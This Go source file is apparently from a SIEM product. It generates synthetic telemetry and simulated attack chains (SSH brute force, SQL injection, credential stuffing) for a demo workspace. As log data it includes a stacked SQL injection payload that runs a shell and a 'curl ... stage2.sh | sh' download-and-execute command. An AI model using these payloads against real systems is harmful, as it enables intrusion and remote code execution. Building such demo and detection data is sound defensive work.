package demo

import (
	"context"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"sync/atomic"
	"time"

	"github.com/phr3nzy/siembox/internal/ingest"
	"github.com/phr3nzy/siembox/internal/model"
)

// Generator emits continuous synthetic microservice telemetry and realistic multi-stage
// security attack chains into an ingest.Sink for the read-only --demo-workspace showcase.
type Generator struct {
	sink     ingest.Sink
	tenantID string
	cycle    atomic.Uint64
}

// NewGenerator creates a deterministic synthetic telemetry and attack-chain generator.
func NewGenerator(sink ingest.Sink, tenantID string) *Generator {
	if tenantID == "" {
		tenantID = "demo"
	}
	return &Generator{
		sink:     sink,
		tenantID: tenantID,
	}
}

// Run emits an immediate synthetic cycle and then repeats every interval until ctx is done.
func (g *Generator) Run(ctx context.Context, interval time.Duration) error {
	if interval <= 0 {
		interval = 5 * time.Second
	}
	if err := g.EmitCycle(ctx, time.Now().UTC()); err != nil {
		if ctx.Err() != nil {
			return nil
		}
		return err
	}

	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return nil
		case tick := <-ticker.C:
			if err := g.EmitCycle(ctx, tick.UTC()); err != nil {
				if ctx.Err() != nil {
					return nil
				}
				return err
			}
		}
	}
}

// EmitCycle generates one cohesive batch of microservice traces, correlated logs,
// service/host metrics, and multi-stage attack chains.
func (g *Generator) EmitCycle(ctx context.Context, now time.Time) error {
	if g.sink == nil {
		return nil
	}
	if now.IsZero() {
		now = time.Now().UTC()
	}
	seq := g.cycle.Add(1)
	baseNS := now.UnixNano()
	ms := int64(time.Millisecond)

	var (
		logs    []model.LogRecord
		spans   []model.SpanRecord
		metrics []model.MetricPoint
	)

	// --- 1. Baseline healthy microservice trace: api-gateway -> auth-service, payments-db, worker ---
	okTraceID := detTraceID(seq, 1)
	gwSpanID := detSpanID(seq, 1)
	authSpanID := detSpanID(seq, 2)
	dbSpanID := detSpanID(seq, 3)
	workerSpanID := detSpanID(seq, 4)

	spans = append(spans,
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS,
			EndTimestamp: baseNS + 42*ms,
			DurationNS:   42 * ms,
			TraceID:      okTraceID,
			SpanID:       gwSpanID,
			Service:      "api-gateway",
			Operation:    "POST /api/v1/orders",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "prod-gw-01",
			Attrs: map[string]string{
				"http.method":      "POST",
				"http.target":      "/api/v1/orders",
				"http.status_code": "200",
				"src_ip":           "192.0.2.15",
				"user.name":        "alice@acme.io",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 3*ms,
			EndTimestamp: baseNS + 11*ms,
			DurationNS:   8 * ms,
			TraceID:      okTraceID,
			SpanID:       authSpanID,
			ParentSpanID: gwSpanID,
			Service:      "auth-service",
			Operation:    "VerifySessionToken",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "prod-auth-01",
			Attrs: map[string]string{
				"user.name": "alice@acme.io",
				"auth.mode": "bearer",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 12*ms,
			EndTimestamp: baseNS + 30*ms,
			DurationNS:   18 * ms,
			TraceID:      okTraceID,
			SpanID:       dbSpanID,
			ParentSpanID: gwSpanID,
			Service:      "payments-db",
			Operation:    "INSERT INTO orders",
			Kind:         "SERVER",
			StatusCode:   "OK",
			Host:         "prod-db-01",
			Attrs: map[string]string{
				"db.system":    "postgresql",
				"db.operation": "INSERT",
			},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 31*ms,
			EndTimestamp: baseNS + 40*ms,
			DurationNS:   9 * ms,
			TraceID:      okTraceID,
			SpanID:       workerSpanID,
			ParentSpanID: dbSpanID,
			Service:      "worker",
			Operation:    "DispatchOrderReceipt",
			Kind:         "CONSUMER",
			StatusCode:   "OK",
			Host:         "prod-worker-01",
			Attrs: map[string]string{
				"messaging.system":      "queue",
				"messaging.destination": "receipts",
			},
		},
	)

	logs = append(logs,
		model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   baseNS + 6*ms,
			IngestTS:    baseNS + 6*ms,
			TraceID:     okTraceID,
			SpanID:      authSpanID,
			Severity:    "INFO",
			SeverityNum: 9,
			Service:     "auth-service",
			Host:        "prod-auth-01",
			Body:        "session verified for alice@acme.io",
			Attrs:       map[string]string{"user.name": "alice@acme.io", "src_ip": "192.0.2.15"},
		},
		model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   baseNS + 35*ms,
			IngestTS:    baseNS + 35*ms,
			TraceID:     okTraceID,
			SpanID:      workerSpanID,
			Severity:    "INFO",
			SeverityNum: 9,
			Service:     "worker",
			Host:        "prod-worker-01",
			Body:        "queued order confirmation email",
			Attrs:       map[string]string{"queue": "receipts"},
		},
	)

	// --- 2. Attack Chain A: SSH brute-force burst -> successful login on bastion-01 ---
	attackerSSH := "198.51.100.42"
	sshUsers := []string{"root", "admin", "ubuntu", "deploy", "postgres", "root", "admin", "ops", "backup", "root"}
	for i, targetUser := range sshUsers {
		ts := baseNS + int64(100+i*25)*ms
		logs = append(logs, model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   ts,
			IngestTS:    ts,
			Severity:    "WARN",
			SeverityNum: 13,
			Service:     "sshd",
			Host:        "bastion-01",
			Body:        fmt.Sprintf("Failed password for %s from %s port %d ssh2", targetUser, attackerSSH, 49100+i),
			Attrs: map[string]string{
				"src_ip":        attackerSSH,
				"user.name":     targetUser,
				"event.category": "authentication",
				"event.outcome": "failure",
				"auth.method":   "password",
			},
		})
	}
	sshSuccessTS := baseNS + 400*ms
	logs = append(logs, model.LogRecord{
		TenantID:    g.tenantID,
		Timestamp:   sshSuccessTS,
		IngestTS:    sshSuccessTS,
		Severity:    "WARN",
		SeverityNum: 13,
		Service:     "sshd",
		Host:        "bastion-01",
		Body:        fmt.Sprintf("Accepted password for deploy from %s port 49125 ssh2", attackerSSH),
		Attrs: map[string]string{
			"src_ip":        attackerSSH,
			"user.name":     "deploy",
			"event.category": "authentication",
			"event.outcome": "success",
			"auth.method":   "password",
		},
	})

	// --- 3. Attack Chain B: HTTP 500 SQLi error span -> child shell/egress log sharing trace_id & host ---
	sqliTraceID := detTraceID(seq, 2)
	sqliGwSpanID := detSpanID(seq, 10)
	sqliDBSpanID := detSpanID(seq, 11)
	compromisedHost := "prod-app-01"
	attackerWebIP := "198.51.100.88"

	spans = append(spans,
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 500*ms,
			EndTimestamp: baseNS + 890*ms,
			DurationNS:   390 * ms,
			TraceID:      sqliTraceID,
			SpanID:       sqliGwSpanID,
			Service:      "api-gateway",
			Operation:    "GET /api/v1/invoices",
			Kind:         "SERVER",
			StatusCode:   "ERROR",
			StatusMsg:    "pq: unterminated quoted string at or near \"' OR 1=1--\"",
			Host:         compromisedHost,
			Attrs: map[string]string{
				"http.method":      "GET",
				"http.target":      "/api/v1/invoices?id=1'%20OR%201=1--;COPY%20(SELECT%201)%20TO%20PROGRAM%20'sh'",
				"http.status_code": "500",
				"src_ip":           attackerWebIP,
				"db.system":        "postgresql",
				"db.error":         "syntax error / stacked query execution",
			},
			Events: []model.SpanEvent{{
				Timestamp: baseNS + 820*ms,
				Name:      "exception",
				Attrs:     map[string]string{"exception.type": "PostgresSQLError", "db.error": "unterminated quoted string"},
			}},
		},
		model.SpanRecord{
			TenantID:     g.tenantID,
			Timestamp:    baseNS + 515*ms,
			EndTimestamp: baseNS + 875*ms,
			DurationNS:   360 * ms,
			TraceID:      sqliTraceID,
			SpanID:       sqliDBSpanID,
			ParentSpanID: sqliGwSpanID,
			Service:      "payments-db",
			Operation:    "SELECT invoices",
			Kind:         "CLIENT",
			StatusCode:   "ERROR",
			StatusMsg:    "SQL injection payload error",
			Host:         compromisedHost,
			Attrs: map[string]string{
				"http.status_code": "500",
				"db.system":        "postgresql",
				"db.statement":     "SELECT * FROM invoices WHERE id = '1'' OR 1=1--'",
				"db.error":         "pq: syntax error",
			},
		},
	)

	shellTS := baseNS + 1100*ms
	logs = append(logs, model.LogRecord{
		TenantID:    g.tenantID,
		Timestamp:   shellTS,
		IngestTS:    shellTS,
		TraceID:     sqliTraceID,
		SpanID:      sqliGwSpanID,
		Severity:    "FATAL",
		SeverityNum: 21,
		Service:     "api-gateway",
		Host:        compromisedHost,
		Body:        "suspicious child shell spawned outbound connection: /bin/sh -c curl -fsSL http://203.0.113.99/stage2.sh | sh",
		Attrs: map[string]string{
			"src_ip":               attackerWebIP,
			"dst_ip":               "203.0.113.99",
			"dst_port":             "4444",
			"process.name":         "sh",
			"process.parent":       "siembox-api",
			"process.command_line": "/bin/sh -c curl -fsSL http://203.0.113.99/stage2.sh | sh",
			"event.category":       "process",
			"bytes_out":            "482910",
		},
	})

	// --- 4. Attack Chain C: Cloudflare WAF credential-stuffing burst ---
	stuffingIP := "203.0.113.77"
	stuffedAccounts := []string{
		"ceo@acme.io", "cfo@acme.io", "secops@acme.io", "devops@acme.io",
		"billing@acme.io", "support@acme.io", "hr@acme.io", "it-admin@acme.io",
	}
	for i, acct := range stuffedAccounts {
		ts := baseNS + int64(1200+i*15)*ms
		logs = append(logs, model.LogRecord{
			TenantID:    g.tenantID,
			Timestamp:   ts,
			IngestTS:    ts,
			Severity:    "WARN",
			SeverityNum: 13,
			Service:     "cloudflare-edge",
			Host:        "app.siembox.com",
			Body:        fmt.Sprintf("POST /api/v1/auth/login 403 WAF block (%s)", acct),
			Attrs: map[string]string{
				"src_ip":           stuffingIP,
				"http.host":        "app.siembox.com",
				"http.method":      "POST",
				"http.target":      "/api/v1/auth/login",
				"http.status_code": "403",
				"cf.ray_id":        fmt.Sprintf("8f00%04x%08x", seq&0xffff, i+1),
				"cf.waf_action":    "block",
				"user.name":        acct,
			},
		})
	}

	// --- 5. Service & host metrics with latency spike exemplar linked to the SQLi trace ---
	metrics = append(metrics,
		model.MetricPoint{
			TenantID:        g.tenantID,
			Timestamp:       baseNS + 900*ms,
			Name:            "http.server.duration_ms",
			Kind:            model.MetricKindHistogram,
			Value:           216.0,
			Count:           2,
			Sum:             432.0,
			Buckets:         []float64{10, 25, 50, 100, 250, 500, 1000},
			BucketCounts:    []uint64{0, 0, 1, 0, 0, 1, 0, 0},
			Service:         "api-gateway",
			Host:            compromisedHost,
			Attrs:           map[string]string{"env": "demo"},
			ExemplarTraceID: sqliTraceID,
			ExemplarSpanID:  sqliGwSpanID,
		},
		model.MetricPoint{
			TenantID:  g.tenantID,
			Timestamp: baseNS + 900*ms,
			Name:      "system.cpu.utilization",
			Kind:      model.MetricKindGauge,
			Value:     0.42 + float64(seq%5)*0.07,
			Count:     1,
			Sum:       0.42 + float64(seq%5)*0.07,
			Service:   "api-gateway",
			Host:      "prod-gw-01",
		},
		model.MetricPoint{
			TenantID:  g.tenantID,
			Timestamp: baseNS + 900*ms,
			Name:      "siem.waf.blocked_requests",
			Kind:      model.MetricKindCounter,
			Value:     float64(len(stuffedAccounts)),
			Count:     uint64(len(stuffedAccounts)),
			Sum:       float64(len(stuffedAccounts)),
			Service:   "cloudflare-edge",
			Host:      "app.siembox.com",
		},
	)

	if err := g.sink.IngestSpans(ctx, g.tenantID, spans); err != nil {
		return err
	}
	if err := g.sink.IngestLogs(ctx, g.tenantID, logs); err != nil {
		return err
	}
	return g.sink.IngestMetrics(ctx, g.tenantID, metrics)
}

func detTraceID(cycle, item uint64) string {
	var b [16]byte
	binary.BigEndian.PutUint64(b[:8], 0x51e4b00000000000|cycle)
	binary.BigEndian.PutUint64(b[8:], item)
	return hex.EncodeToString(b[:])
}

func detSpanID(cycle, item uint64) string {
	var b [8]byte
	binary.BigEndian.PutUint32(b[:4], uint32(cycle))
	binary.BigEndian.PutUint32(b[4:], uint32(item))
	return hex.EncodeToString(b[:])
}
